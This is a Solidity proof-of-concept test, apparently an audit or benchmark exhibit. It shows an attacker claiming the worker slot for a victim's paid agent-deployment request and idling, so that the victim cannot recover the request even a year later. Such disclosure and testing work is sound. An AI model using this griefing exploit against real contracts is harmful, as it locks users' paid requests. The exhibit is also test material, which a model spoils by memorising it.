// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L15_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);
    address constant LEGIT_WORKER = address(0x1234);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _setupPayment();
        _fundVictim();

        // Request 1: legitimate worker claims it before the attack (probe baseline).
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createAgent(pid1);

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker should claim fresh request");

        // Request 2: victim pays fees, attacker claims the worker slot and idles.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createAgent(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // No permissionless timeout/reassignment exists even after a long delay.
        vm.warp(block.timestamp + 365 days);

        vm.startPrank(VICTIM);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "victim must not be able to recover the claimed request");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker remains assigned worker");

        _impact("token_decimals", 18);
    }
}
